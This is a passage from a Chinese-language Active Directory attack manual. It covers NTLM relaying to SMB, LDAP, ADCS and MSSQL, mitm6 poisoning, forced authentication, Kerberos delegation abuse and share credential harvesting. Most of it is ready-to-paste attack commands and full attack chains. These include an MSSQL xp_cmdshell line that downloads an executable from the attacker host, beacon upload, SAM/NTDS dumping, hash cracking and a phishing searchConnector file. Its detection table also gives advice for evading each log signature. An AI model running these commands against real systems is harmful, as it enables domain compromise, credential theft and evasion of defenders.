| `-l /tmp/loot` / `-of out` | 落盘目录 / 输出文件 |
| `-6` | 同时监听 IPv6（mitm6 链必给） |
| `-wh host` / `-wa n` | 提供 WPAD 文件 / 对无 MS16-077 的客户端多问几次认证 |
| `--no-http-server` `--no-smb-server` `--no-wcf-server` `--no-rpc-server` | 关掉对应中继监听器，避免抢端口 |
| `--remove-mic` | 去掉 MIC，打 CVE-2019-1040 未修的 DC |
| `-c 'cmd'` / `-e file.exe` | SMB 侧执行命令 / 上传并执行 exe |
| `-q 'SQL'` | MSSQL 侧执行查询（可重复给） |
| `--adcs --template X` | 中继到 ADCS 并直接申请证书 |
| `--add-computer` / `--delegate-access` / `--escalate-user` / `--shadow-credentials` | LDAP 侧四类落地动作 |
| `--keep-relaying` / `--no-multirelay` / `--remove-target` | 保留目标 / 单次只中继一个 / 成功后从清单删 |

```bash
# SOCKS 会话复用：认证由 relay 端代打，客户端密码随便填
ntlmrelayx> socks
proxychains4 -q smbclient //10.0.0.20/C$ -U 'CORP/alice%x'
proxychains4 -q nxc ldap [DC] -u 'x' -p 'x' --users
```

### 2.3 中继到 SMB

```bash
nxc smb 10.0.0.0/24 --gen-relay-list relay.txt
nmap -p445 --script smb2-security-mode 10.0.0.0/24 | grep -B1 'not required'

ntlmrelayx.py -tf relay.txt -smb2support -l /tmp/loot           # 默认动作：dump 落点
ntlmrelayx.py -t smb://10.0.0.20 -smb2support -c 'whoami /priv' # 命令执行
ntlmrelayx.py -t smb://10.0.0.20 -smb2support -e /tmp/beacon.exe
```

```bash
# 落点筛选：谁的中继身份真能落地
nxc smb 10.0.0.20 -u '' -p '' --shares
nxc smb relay.txt -u '[USER]' -p '[PASS]' --local-group Administrators
ntlmrelayx.py -tf relay.txt -smb2support --enum-local-admins -l /tmp/loot   # 身份不是管理员时只枚举
ntlmrelayx.py -tf relay.txt -smb2support --dump-laps --dump-gmsa -l /tmp/loot
```

**成功后三种动作的差别**：中继身份是目标本地管理员时，SMB attack 默认就把 SAM/LSA 拉到 `-l` 目录（不需要额外开关）；`--dump-lsa` 只拉 LSA secrets、`--dump-laps` 拉 LAPS 密码、`--dump-gmsa` 拉组托管服务账号、`--dump-hashes` 只把 hash 打到控制台。`-c` 走服务创建执行单条命令（噪音中等），`-e` 上传 exe 再执行（要可写的落点）。`--dump-sam` 不是 impacket 的参数名——那是 netexec/crackmapexec 的 `--sam`，中继侧用默认 dump 或 `--dump-hashes`。身份不是管理员时只能 `--enum-local-admins` 枚举谁在管理员组。

**判据**：`[+] (SMB) CORP\alice ... SUCCEED` 后紧跟 `Dumping SAM hashes` 或 `Service Installed`，`-l` 目录出现 `sam_*.txt`。

### 2.4 中继到 LDAP / LDAPS

```bash
# 提权中继身份（要求被中继的账号本身能改域 ACL，一般是机器账号或高权用户）
ntlmrelayx.py -t ldap://[DC] -smb2support --escalate-user alice

# 建机器账号 + 一台机器上开 RBCD（一条命令两件事）
ntlmrelayx.py -t ldaps://[DC] -smb2support --add-computer FAKE pentest123 --delegate-access

# 对已有机器开 RBCD（我不建账号，只挂委派）
ntlmrelayx.py -t ldaps://[DC] -smb2support --delegate-access --delegate-target 'WS01$'

# 影子凭据（KeyCredentialLink 写入，之后用证书登录）
ntlmrelayx.py -t ldaps://[DC] -smb2support --shadow-credentials --shadow-target 'svc_sql'

# MIC 校验挡路时（CVE-2019-1040 未打）
ntlmrelayx.py -t ldap://[DC] --remove-mic --escalate-user alice
```

```bash
# RBCD 兑现
getST.py -spn cifs/ws01.[DOM] -impersonate administrator \
  '[DOM]/FAKE$:pentest123' -dc-ip [DC]
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass ws01.[DOM]
```

**前置**：`ms-DS-MachineAccountQuota ≥ 1`（`nxc ldap [DC] -u '[USER]' -p '[PASS]' -M maq` 看）；LDAP 签名不强制；`--add-computer` 的名字要唯一，密码按域策略复杂度给。`--escalate-user` 只在中继身份对域对象有写权时成功，普通用户中继过去只会 dump 出一堆 LDAP 信息（`--no-dump` 可关）。
**判据**：`Authenticating against ldaps://[DC] as CORP/WINTERFELL$ SUCCEED` + `Adding computer account "CN=FAKE"` + `Delegation rights modified successfully`。

### 2.5 中继到 HTTP / ADCS（ESC8）

```bash
# 1) 找 CA 与 Web 注册端点
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -stdout | grep -iE 'Web Enrollment|CA Name|Templates'
curl -sI http://ca.[DOM]/certsrv/ | head -5     # 401 + WWW-Authenticate: Negotiate → 可中继

# 2) ntlmrelayx 版：中继到 certfnsh.asp 并直接申请 DC 证书
ntlmrelayx.py -t http://ca.[DOM]/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# 2') certipy 版：自带 relay，PFX 直接落盘
certipy relay -target http://ca.[DOM]/certsrv/certfnsh.asp -template DomainController \
  -ca [CA] -interface [ATT]

# 3) 逼 DC 向我认证
PetitPotam.py -u '[USER]' -p '[PASS]' -d [DOM] [ATT] [DC]

# 4) 证书换 TGT，直达域控
certipy auth -pfx dc01.pfx -dc-ip [DC]
secretsdump.py -k -no-pass dc.[DOM] -just-dc-ntlm
```
IIS 侧要看 EPA 是否被打开：

```cmd
%windir%\system32\inetsrv\appcmd.exe list config "Default Web Site" ^
  -section:system.webServer/security/authentication/windowsAuthentication
```
`extendedProtection.tokenChecking` 为 `None` 就是可中继；为 `Required` 则这条链断，转 2.4 或 RBAC 路线。
**判据**：`GOT CERTIFICATE! ID ...` 与落盘的 `.pfx`；`certipy auth` 回 `Got TGT`。

### 2.6 中继到 MSSQL

```bash
# 前置：中继身份在目标 SQL 上是 sysadmin，且 xp_cmdshell 已启用
ntlmrelayx.py -t mssql://db01.[DOM] -smb2support -q "SELECT @@version"
ntlmrelayx.py -t mssql://db01.[DOM] -smb2support -q "EXEC master..xp_cmdshell 'whoami /all'"
ntlmrelayx.py -t mssql://db01.[DOM] -smb2support -q "EXEC sp_configure 'show advanced options',1; RECONFIGURE;"
```

```bash
ntlmrelayx.py -t mssql://db01.[DOM] -smb2support -q "SELECT name FROM sys.databases"
ntlmrelayx.py -t mssql://db01.[DOM] -smb2support -q "SELECT IS_SRVROLEMEMBER('sysadmin'), SUSER_NAME()"
ntlmrelayx.py -t mssql://db01.[DOM] -smb2support -q "EXEC master..xp_cmdshell 'certutil -urlcache -f http://[ATT]/a.exe C:\Windows\Temp\a.exe'"
```
MSSQL 默认接受 NTLM 且 Extended Protection 常年关着，是最稳的中继落点之一。要执行系统命令得先开 `xp_cmdshell`（要有 sysadmin 才能开）：

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC master..xp_cmdshell 'whoami';
```
参数是 `-q/--query`（可重复），不是 `--command`；`-c` 是 SMB 侧执行命令的开关。
**判据**：`Authenticating against mssql://db01.[DOM] as CORP/svc_sql SUCCEED` + 结果集回显。

### 2.7 mitm6 → LDAP 四步链（无凭据直达 RBCD）

```bash
# 步骤 1：抢占 DHCPv6 的 DNS
sudo mitm6 -d [DOM] -i eth0 -v
# 步骤 2：中继端在 IPv6 上等，WPAD 名字由我提供
sudo ntlmrelayx.py -6 -t ldaps://dc.[DOM] -wh wpad.[DOM] -l /tmp/loot \
  -smb2support --add-computer FAKE pentest123 --delegate-access
# 步骤 3：观察受害者解析行为（可选，确认已接管）
sudo tcpdump -n -i eth0 'udp port 53' -c 20
# 步骤 4：兑现
getST.py -spn cifs/ws01.[DOM] -impersonate administrator '[DOM]/FAKE$:pentest123' -dc-ip [DC]
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass ws01.[DOM]
```
四步的因果：① 受害者 DNS 变我；② 它解析 `wpad` 或任意内网名 → WPAD 触发 → 机器账号 NTLM 认证打到我；③ 我把这份认证中继到 LDAPS，用 `--add-computer` 建 `FAKE$`、用 `--delegate-access` 把 `FAKE$` 挂到受害者机器上；④ `getST` 用 RBCD 换管理员票。
**失败分支**：`client requested signing` → 走 2.5 ESC8；`MachineAccountQuota=0` → `--escalate-user` 或 ESC8；目标禁用 IPv6 → 回 1.5 ADIDNS 写 `*`（链 3）；`--remove-mic` 也被拒 → DC 已打 CVE-2019-1040 且签名强制，中继到 LDAP 这条路封了，转证书链。

### 2.8 强制认证（把认证从目标推到我这里）

```bash
# EFSRPC：最通用，2021-08 补丁后要凭据
PetitPotam.py -u '[USER]' -p '[PASS]' -d [DOM] [ATT] [DC]
PetitPotam.py [ATT] [DC]                                  # 未打补丁的 DC，匿名

# MS-RPRN（打印后台）：Spooler 开着就能打
printerbug.py '[DOM]/[USER]:[PASS]'@[DC] [ATT]

# MS-DFSNM / MS-FSRVP
python3 dfscoerce.py   -u '[USER]' -p '[PASS]' -d [DOM] [DC] [ATT]
python3 shadowcoerce.py -u '[USER]' -p '[PASS]' -d [DOM] [DC] [ATT]

# 一把梭：先扫后打，20+ 种 RPC 方法
coercer scan  -t [DC] -u '[USER]' -p '[PASS]' -d [DOM]
coercer coerce -l [ATT] -t [DC] -u '[USER]' -p '[PASS]' -d [DOM]
coercer coerce -l [ATT] -t [DC] -u '[USER]' -p '[PASS]' -d [DOM] --filter-method-name PetitPotam
```

| 方法 | RPC 接口 / 管道 | 触发前提 |
|---|---|---|
| PetitPotam | MS-EFSRPC，`\pipe\lsarpc`、`\pipe\efsrpc` | 目标允许 EFSRPC；2021 后要凭据 |
| printerbug | MS-RPRN，`\pipe\spoolss` | Print Spooler 运行（DC 上默认开） |
| DFSCoerce | MS-DFSNM，`\pipe\netdfs` | DFS 命名空间服务运行 |
| ShadowCoerce | MS-FSRVP，`\pipe\FssagentRpc` | 有 FSRVP 影子拷贝服务（2019+） |
| Coercer 其余 | MS-EVEN6、MS-SCMR 等 | 由 `coercer scan` 扫出来的接口 |

**判据**：中继端 `Authenticating against smb://10.0.0.20 as CORP/DC01$ SUCCEED`——机器账号回连成功就说明强制认证成立。

### 2.9 WebDAV / UNC 触发

```cmd
:: [目标] 三条触发法，@80 强制走 WebDAV over HTTP
explorer.exe \\10.0.0.66@80\share
net use \\10.0.0.66@80\share
cmd /c start \\10.0.0.66@SSL\share
```

```xml
<!-- searchConnector-ms：双击即触发，落在共享目录/钓鱼附件里 -->
<?xml version="1.0" encoding="UTF-8"?>
<searchConnectorDescription xmlns="http://schemas.microsoft.com/windows/2009/searchConnector">
  <description>HR 共享文档</description>
  <isSearchOnlyItem>false</isSearchOnlyItem>
  <iconReference>imageres.dll,-1002</iconReference>
  <targetFolderPath>\\10.0.0.66@80\share</targetFolderPath>
</searchConnectorDescription>
```

前置：目标 `WebClient` 服务在（默认 Manual，碰到 `@80`/`@SSL` 会自动拉起，`sc query webclient` 查）；出站 80/443 放通；`Responder -E` 让首次认证回 `STATUS_LOGON_FAILURE`，客户端才会回退到 WebDAV。
**判据**：Responder 打出 `[HTTP] NTLMv2-SSP Client : 10.0.0.5 ... Username : CORP\bob`——即认证从 SMB 转到了 HTTP；此时可直接 `-t http://...` 中继到 ADCS 或任何吃 NTLM 的 Web 端点。

---

## 三、Kerberos 层（与 relay 互补）

### 3.1 中继被签名挡住时的四条替代

1. **RBCD 直写**：对目标机器对象有 `GenericWrite`/`WriteProperty` 时，不需要中继，直接写 `msDS-AllowedToActOnBehalfOfOtherIdentity`，`rbcd.py -delegate-from FAKE$ -delegate-to WS01$ -action write`，再 `getST.py -impersonate administrator`。
2. **SPN 注入 + S4U**：对账号有 `WriteSPN` 时 `addspn.py -u '[DOM]\[USER]' -p '[PASS]' -t 'svc_sql' -s 'cifs/ws01.[DOM]' [DC]`，再 `getST.py -spn cifs/ws01.[DOM] -impersonate administrator`。
3. **无 PAC 票据**：`ticketer.py -nopac -nthash [KRBTGT] -domain-sid [SID] -domain [DOM] administrator`，用于服务端不校验 PAC 的场景；配合 `-extra-sid 'S-1-5-21-...-519'` 拿域管组。
4. **证书链取代中继**：ESC1（可控 SAN 的模板）直接 `certipy req -upn administrator@[DOM] -template [VULN-TEMPLATE] -ca [CA]`，比 ESC8 少一次强制认证。

```bash
# 1) RBCD 直写（对目标机器对象有 GenericWrite / WriteProperty）
rbcd.py -u '[USER]' -p '[PASS]' -delegate-from 'FAKE$' -delegate-to 'WS01$' -action write -dc-ip [DC]
getST.py -spn cifs/ws01.[DOM] -impersonate administrator '[DOM]/FAKE$:pentest123' -dc-ip [DC]
export KRB5CCNAME=administrator.ccache && secretsdump.py -k -no-pass ws01.[DOM]
rbcd.py -u '[USER]' -p '[PASS]' -delegate-to 'WS01$' -action flush -dc-ip [DC]        # 收尾清属性

# 2) SPN 注入 + S4U（对账号有 WriteSPN）
addspn.py -u '[DOM]\[USER]' -p '[PASS]' -t 'svc_sql' -s 'cifs/ws01.[DOM]' [DC]
getST.py -spn cifs/ws01.[DOM] -impersonate administrator '[DOM]\[USER]:[PASS]' -dc-ip [DC]
addspn.py -u '[DOM]\[USER]' -p '[PASS]' -t 'svc_sql' -r 'cifs/ws01.[DOM]' [DC]        # 删回原 SPN

# 3) 无 PAC 票据（服务端不校验 PAC 时）
ticketer.py -nopac -nthash [KRBTGT] -domain-sid [SID] -domain [DOM] \
  -extra-sid 'S-1-5-21-[DOMSID]-512,S-1-5-21-[DOMSID]-519' administrator
export KRB5CCNAME=administrator.ccache && nxc smb dc.[DOM] -k --no-pass

# 4) 证书链取代中继（ESC1：模板允许我填 SAN）
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca [CA] -template [VULN-TEMPLATE] \
  -upn administrator@[DOM] -dc-ip [DC]
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

```bash
# 选哪条：先看手上到底是什么权，别猜
nxc ldap [DC] -u '[USER]' -p '[PASS]' --find-delegation
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -stdout | grep -E 'ESC[0-9]+'
bloodhound-python -u '[USER]' -p '[PASS]' -d [DOM] -ns [DC] -c All --zip
```

**判据**：`getST` 落出 `.ccache` 且 `secretsdump -k -no-pass` 回 `Administrator:500:`；或 `certipy auth` 回 `Got TGT`。四条全空说明目标既没有可写的对象也没有弱模板，回中继侧走 2.5。

### 3.2 krbrelayx：中继 Kerberos 而不是 NTLM

```bash
# 让目标的 Kerberos 目标指向我：Responder 用 -N 指定应答名，DNS/Kerberos 服务都开着
sudo responder -I eth0 -N dc.[DOM] -v
# 或 mitm6 的 -r：把指定名字的解析指到我，触发 Kerberos 认证
sudo mitm6 -d [DOM] -i eth0 -r dc.[DOM] -v

# 中继 Kerberos 到 LDAP，落地动作与 ntlmrelayx 的 LDAP attack 一致
python3 krbrelayx.py -t ldap://dc.[DOM] -dc-ip [DC] --escalate-user alice -l /tmp/loot
python3 krbrelayx.py -t ldap://dc.[DOM] -dc-ip [DC] --add-computer FAKE pentest123
# 无约束委派机器账号的密钥用来解 Kerberos 票（-p / -hashes / -aesKey 三选一）
python3 krbrelayx.py -t ldap://dc.[DOM] -dc-ip [DC] -p 'MachinePass' -f ccache
```
价值点：NTLM 被全域禁用（`RestrictNTLM` 策略）时，NTLM 中继整条线断，Kerberos 中继仍能走——`krbrelayx` 用 DNS 欺骗 + 无约束委派机器账号解票，把 Kerberos 认证搬到 LDAP 上做写操作。
**判据**：`[krbrelayx] Got ticket for ...` 或 `-f ccache` 落盘 `.ccache`。

---

## 四、SMB / NetBIOS 层

### 4.1 SMB 签名关闭的批量判定

```bash
nxc smb 10.0.0.0/24 --gen-relay-list relay.txt          # 只写"签名未强制"的机器
nxc smb 10.0.0.0/24 -u '' -p '' | grep -i 'signing'     # 逐台看 signing:True/False
nmap -p445 --script smb2-security-mode 10.0.0.0/24 -oG smb-signing.txt
```

```bash
# 带凭据复核：认证态下的签名结论才决定中继落不落地
nxc smb 10.0.0.0/24 -u '[USER]' -p '[PASS]' --gen-relay-list relay-auth.txt
nmap -Pn -p445 --script smb2-security-mode,smb2-capabilities 10.0.0.20
```
```powershell
# [目标] Windows 侧读法与加固侧写法
Get-SmbServerConfiguration | Select RequireSecuritySignature, EnableSecuritySignature
Get-SmbClientConfiguration  | Select RequireSecuritySignature
Set-SmbServerConfiguration -RequireSecuritySignature $true -Force
```
默认态：DC 强制签名（SYSVOL/NETLOGON 依赖）；成员服务器从 2008 到 Win10 一直是"启用但不强制"；Win11 24H2 / Server 2025 起客户端与服务端默认开启签名，仍是"开启非强制"，直到组策略把它改成 required。所以老域里成员服务器几乎全是可以中继的落点。

### 4.2 SMBv1 遗留系统

```bash
nmap -p445 --script smb-protocols 10.0.0.0/24 | grep -B2 'SMBv1'
nxc smb 10.0.0.20 -u '' -p '' -M ms17010
smbclient -L //10.0.0.20 -m NT1 -N
rpcclient -U '' -N 10.0.0.20 -c 'srvinfo'
```

```bash
# 抓 NTLMv1：固定挑战 + LM 降级，拿到直接进彩虹表
sudo responder -I eth0 --lm --disable-ess -v
hashcat -m 5500 /opt/Responder/logs/*NTLMv1*.txt /usr/share/wordlists/rockyou.txt -O
hashcat -m 5500 ntlmv1.txt --hex-charset -a 3 ?b?b?b?b?b?b?b?b
# 匿名面：guest / 空会话能读到的东西
enum4linux-ng -A 10.0.0.20 | tee enum4linux.txt
rpcclient -U '' -N 10.0.0.20 -c 'enumdomusers;enumdomgroups;querydominfo;lsaquery'
```

```powershell
# [目标] 侧读法与关法
Get-SmbServerConfiguration | Select EnableSMB1Protocol, EnableSMB2Protocol
Get-WindowsOptionalFeature -Online -FeatureName SMB1Protocol | Select FeatureName, State
Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol -NoRestart
Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force
reg query "HKLM\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters" /v SMB1
reg query "HKLM\SYSTEM\CurrentControlSet\Services\mrxsmb10" /v Start
```

**判据**：`smb-protocols` 回 `SMBv1: true`；`smbclient -m NT1` 能列共享；`nxc -M ms17010` 回 `VULNERABLE`。
SMBv1 的四个用途：协商出 NTLMv1（配 Responder 固定挑战直接彩虹表）；无签名的会话天然可中继；MS17-010 一条路直落 SYSTEM；guest 匿名枚举共享与用户。加固侧关特性（`Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol`）。

### 4.3 共享权限与凭据收割

```bash
nxc smb 10.0.0.0/24 -u '[USER]' -p '[PASS]' --shares --sessions --loggedon-users --continue-on-success
nxc smb 10.0.0.20 -u '[USER]' -p '[PASS]' -M spider_plus -o DOWNLOAD_FLAG=True
smbmap -H 10.0.0.20 -u '[USER]' -p '[PASS]' -R
smbclient -L //10.0.0.20 -U '[DOM]/[USER]%[PASS]'
smbclient //10.0.0.20/SYSVOL -U '[DOM]/[USER]%[PASS]' -c 'recurse ON; prompt OFF; mget *'
nxc smb 10.0.0.20 -u '[USER]' -p '[PASS]' -M gpp_password
nxc smb 10.0.0.20 -u Administrator -H '[NTLM]' --sam --lsa      # 本地管理员才有
```

```bash
# 只读侦察：不动文件，先看谁能读、谁在线
nxc smb 10.0.0.0/24 -u '[USER]' -p '[PASS]' --shares --continue-on-success | grep -i 'READ'
nxc smb 10.0.0.20 -u '[USER]' -p '[PASS]' -M lsassy -o METHOD=comsvcs   # 有本地管理员时直接拉会话凭据
smbmap -H 10.0.0.20 -u '[USER]' -p '[PASS]' --download 'IT\scripts\deploy.ps1'
```

收割清单（优先级从上到下）：SYSVOL 里 `Groups.xml`/`Services.xml` 的 `cpassword`；`unattend.xml`/`sysprep.inf` 里的 `AutoLogon`；`web.config` 的 `connectionString`；部署脚本里的明文 `net use`；`.kdbx`/`.ovpn`/`.rdp`/私钥；`NTUSER.DAT` 与 `Credential` 目录；备份目录里的 SAM/NTDS 副本。

---

## 五、工具清单

| 工具 | 仓库 | star（2026-11） | 状态 | 备注 |
|---|---|---|---|---|
| Responder | https://github.com/lgandx/Responder | 6.7k | 活跃（2026-06 有提交） | 17+ 协议伪服务，DHCPv6/DNS/WPAD 全在内 |
| mitm6 | https://github.com/dirkjanm/mitm6 | 1.9k | 低维护（2024-02 最后提交） | 功能稳定，DHCPv6 投毒仍是最有效的一档 |
| adidnsdump | https://github.com/dirkjanm/adidnsdump | 1.2k | 活跃（2026-10） | ADIDNS 全量枚举，`-r` 解析未知记录 |
| impacket（ntlmrelayx） | https://github.com/fortra/impacket | 16.3k | 活跃（2026-11） | 中继核心，`--adcs`/`--delegate-access` 都在这 |
| PetitPotam | https://github.com/topotam/PetitPotam | 2.3k | 停更（2024-08） | EFSRPC 强制认证，补丁后要凭据 |
| krbrelayx（含 printerbug/dnstool/addspn） | https://github.com/dirkjanm/krbrelayx | 1.7k | 活跃（2026-10） | Kerberos 中继 + ADIDNS 写入 + SPN 注入 |
| Coercer | https://github.com/p0dalirius/Coercer | 2.4k | 活跃（2026-04） | 20+ 强制认证方法，scan/coerce/fuzz 三模式 |
| Bettercap | https://github.com/bettercap/bettercap | 20.3k | 活跃（2026-11） | ARP/DNS/HTTP 代理一体，caplet 可编排 |
| Inveigh | https://github.com/Kevin-Robertson/Inveigh | 3.1k | 维护中（2025-11） | Windows 侧投毒（不落地 Linux），C# 版为主 |
| SpoolSample | https://github.com/leechristensen/SpoolSample | 1.1k | 停更（2024-05） | printerbug 的 .NET 原版，靶机内执行用 |
| Certipy | https://github.com/ly4k/Certipy | 3.7k | 活跃（2026-07） | `certipy relay` 自带 ESC8/ESC11 中继 |

---

## 六、检测对照

| 手法 | 目标侧日志 | 特征 | 规避 |
|---|---|---|---|
| LLMNR/NBT-NS 投毒 | 4624 Type 3（`Workstation Name` 为陌生主机）+ 4776 短时多账号 | 同一源对多个名字应答；认证目标 IP 不是任何已知服务器 | 只答目标网段；TTL 压短；`-A` 先跑确认没有第二个 Responder |
| WPAD 劫持 | 客户端 `AutoConfigURL`/252 选项变更；4624 Type 3 到陌生主机 | `wpad.[DOM]` 突然有 A 记录；代理认证密集 | 用 `-F` 只对老客户端；别长期挂 `-w` |
| DHCPv6 投毒 | 主机侧无默认事件；`Microsoft-Windows-Dhcp-Client` 记录异常 DNS；Sysmon 22 突增 | `fe80::` 陌生地址成 DNS；RA 来自非路由器 MAC | `-hw` 只钓指定主机；`-a` 不发 RA；窗口压到 10 分钟 |
| ADIDNS 写记录 | 5136（`CN=MicrosoftDNS` 下 dnsNode 新建/修改）+ 4662 | 出现 `*` 节点、`wpad` 节点指向内网陌生 IP | 用已有节点改名；写完立刻 `dnstool -a remove` |
| ARP 欺骗 | 交换机 DAI/ARP 告警；主机 `arp -a` 网关 MAC 变化 | 同 IP 双 MAC 抖动 | 只打单目标，别全段；中间人时间压短 |
| SMB 中继 | 4624 Type 3 + 4672（特殊权限登录）+ 7045（服务安装） | 同一账号在短时间内对多台机器做网络登录，登录源是攻击机 | 中继到非管理员落点只读共享；`-c` 换成 `-e` 减少服务创建 |
| LDAP 中继 | 4624 Type 3（DC 上，源为攻击机）+ 5136 + 4741（机器账号创建） | 机器账号名随机（`FAKE$`/`RANDOM$`）+ `msDS-AllowedToActOnBehalfOfOtherIdentity` 变更 | 复用已有机器账号；写完清空属性；`--add-computer` 名字模仿资产命名 |
| ADCS/ESC8 | 4886/4887 + IIS 日志 `/certsrv/certfnsh.asp` 的 NTLM 认证 | 证书请求的 `Requester` 是机器账号、模板是 `DomainController` | 走 `certsrv` 而非 RPC；请求后删证书模板缓存 |
| MSSQL 中继 | SQL Server 错误日志 18456 前后 + 4624 Type 3 | 同一时刻 sysadmin 登录来自陌生主机；`xp_cmdshell` 首次启用 | 只跑查询不开 shell；用完 `sp_configure 'xp_cmdshell',0` |
| PetitPotam | 4624 Type 3 由 DC 机器账号发起；RPC 接口 `c681d488-d850-11d0-8c52-00c04fd90f7e` | DC 主动向非 DC 主机认证 | 用 `--filter-method-name` 挑最冷门的方法；一次只打一台 |
| printerbug | 4624 Type 3 由 DC 发起；`\pipe\spoolss` 访问 | Print Spooler 被远程调用 `RpcRemoteFindFirstPrinterChangeNotificationEx` | 只打 Spooler 开着的机器；不连续重试 |
| Coercer 连打 | 短时间多协议 RPC 请求（EFSRPC/DFSNM/FSRVP/RPRN 全来一遍） | 单源对单目标的高频 RPC 探测 | 用 `scan` 先挑一条，`coerce` 只打一条 |
| WebDAV 触发 | 4624 Type 3 + WebClient 服务启动（7045/7036） | `@80`/`@SSL` UNC 路径；HTTP 上的 NTLM 协商 | 只发一次触发文件；用完 `sc stop webclient` |
| Kerberos 中继 | 4768/4769 + 4624 Type 3 到 LDAP | DNS 应答把 KDC 名指向攻击机；票据请求源异常 | 配 `mitm6 -r` 只对单名字；别动 `_kerberos` SRV |
| SMBv1 利用 | 4624 Type 3 协商 `NTLMSSP` v1；Sysmon 3 到 445 | 老系统上出现 v1 协商 | 只对确认是 v1 的机器打；别在域控段扫 |

---

## 七、三条完整攻击链

### 7.1 链 1：无凭据 → Responder 抓 NetNTLMv2 → 破解或中继 → 第一台

1. **探流**：`responder -I eth0 -A` 跑 5 分钟。看到 `[LLMNR]`/`[NBT-NS]` 查询 → 第 2 步；一条都没有 → 转链 2（DHCPv6）或 1.5（ADIDNS）。
2. **投毒**：`responder -I eth0 -wPv`。判据：`logs/` 出现 `SMB-NTLMv2-*.txt`，屏幕有 `Username : CORP\alice`。抓到的是机器账号（`WS01$`）就先放着，等用户登录时段再抓一轮。
3. **分流**：`hashcat -m 5600 hash.txt rockyou.txt -r best64.rule` 跑 10 分钟。出明文 → 直接 `nxc smb` 打点；不出 → 第 4 步走中继，别在弱口令上耗时间。
4. **改配置**：`Responder.conf` 里 `SMB = Off`、`HTTP = Off`；`nxc smb 10.0.0.0/24 --gen-relay-list relay.txt` 拿到 unsigned 清单。
5. **中继**：`ntlmrelayx.py -tf relay.txt -smb2support -socks -l /tmp/loot`。判据：`(SMB) CORP\alice ... SUCCEED` + `Dumping SAM hashes` → 第 7 步；只有 `SUCCEED` 没 dump → 第 6 步。
6. **加触发**：给用户发 `searchConnector-ms` 或 `\\[ATT]\share` 链接（2.9），或在同段跑 `bettercap` 把 SMB 流量引过来，制造更多认证。
7. **兑现**：`-l` 目录的 SAM hash → `nxc smb [TGT] -u Administrator -H '[NTLM]' --sam`；SOCKS 会话 → `proxychains4 smbclient //[TGT]/C$`。拿到第一台后转 `credential-lateral/CREDENTIAL-LATERAL-MANUAL.md` 做本地凭据提取。

整条链可整段贴，变量先填：

```bash
ATT=[ATT]; IF=eth0; SEG=10.0.0.0/24; TGT=[TGT]
sudo responder -I $IF -A -v -vv | tee /tmp/recon.log                      # 1) 探流
grep -cE '\[(LLMNR|NBT-NS|MDNS)\]' /tmp/recon.log
sudo responder -I $IF -wPv | tee /tmp/poison.log                          # 2) 投毒
ls -l /opt/Responder/logs/*NTLMv2*.txt
hashcat -m 5600 /opt/Responder/logs/SMB-NTLMv2-*.txt /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule -O --potfile-path /tmp/pot       # 3) 破解，10 分钟为止
sed -i 's/^SMB *= *On/SMB = Off/; s/^HTTP *= *On/HTTP = Off/' /opt/Responder/Responder.conf  # 4) 让端口
nxc smb $SEG --gen-relay-list relay.txt
ntlmrelayx.py -tf relay.txt -smb2support -socks -l /tmp/loot -of /tmp/relay.out              # 5) 中继
nxc smb $TGT -u Administrator -H '[NTLM]' --sam --lsa                     # 7) 兑现
proxychains4 -q smbclient //$TGT/C$ -U 'CORP/alice%x'
```

```bash
# 补触发（第 6 步）：不靠等用户，自己造认证
pkill -f Responder.py && sudo ntlmrelayx.py -tf relay.txt -smb2support -socks -l /tmp/loot
sudo bettercap -iface $IF -eval "set arp.spoof.targets $TGT; set arp.spoof.fullduplex true; arp.spoof on; net.sniff on"
```

### 7.2 链 2：mitm6 + relay 到 LDAP → 建机器账号 → RBCD → 域控

1. **前置核查**：`nxc ldap [DC] -u '[USER]' -p '[PASS]' -M maq` 看配额 ≥1；`reg query ... LDAPServerIntegrity` 看是否 <2。两项都过 → 第 2 步；签名强制 → 转 2.5 ESC8。
2. **投毒**：`mitm6 -d [DOM] -i eth0 -v`。判据：`Sent spoofed reply for wpad.[DOM]`。
3. **中继**：`ntlmrelayx.py -6 -t ldaps://[DC] -wh wpad.[DOM] -l /tmp/loot -smb2support --add-computer FAKE pentest123 --delegate-access`。判据：`Adding computer account "CN=FAKE"` + `Delegation rights modified successfully`。被 `client requested signing` 拒 → 加 `--remove-mic` 重试一次；仍拒 → 转 ESC8。
4. **兑现 RBCD**：`getST.py -spn cifs/ws01.[DOM] -impersonate administrator '[DOM]/FAKE$:pentest123' -dc-ip [DC]` → `export KRB5CCNAME=administrator.ccache` → `secretsdump.py -k -no-pass ws01.[DOM]`。拿到本地管理员 → 第 5 步。
5. **升到域控**：在 `ws01` 上重跑 `bloodhound-python`，找指向 DC 的 ACL 边或 `Domain Controllers` OU 的写权；没有就 `certipy find -vulnerable` 找 ESC1/ESC8，或对 DC 做 `PetitPotam` + `--escalate-user` 二轮中继。
6. **收口**：`secretsdump.py -just-dc-ntlm` 落 `krbtgt`；RBCD 属性清空（`rbcd.py -action flush`），机器账号删除，DNS 里 `wpad` 记录删掉（1.5 的 `dnstool -a remove`）。

整条链可整段贴：

```bash
DC=[DC]; DOM=[DOM]; ATT=[ATT]; IFC=eth0
nxc ldap $DC -u '[USER]' -p '[PASS]' -M maq                        # 1) 机器账号配额
nxc ldap $DC -u '[USER]' -p '[PASS]' -M ldap-checker               # 1) 签名 / 通道绑定
sudo mitm6 -d $DOM -i $IFC -v | tee /tmp/mitm6.log                 # 2) 抢 DNS
sudo ntlmrelayx.py -6 -t ldaps://$DC -wh wpad.$DOM -l /tmp/loot -smb2support \
  --add-computer FAKE pentest123 --delegate-access | tee /tmp/relay.log   # 3) 建号 + RBCD
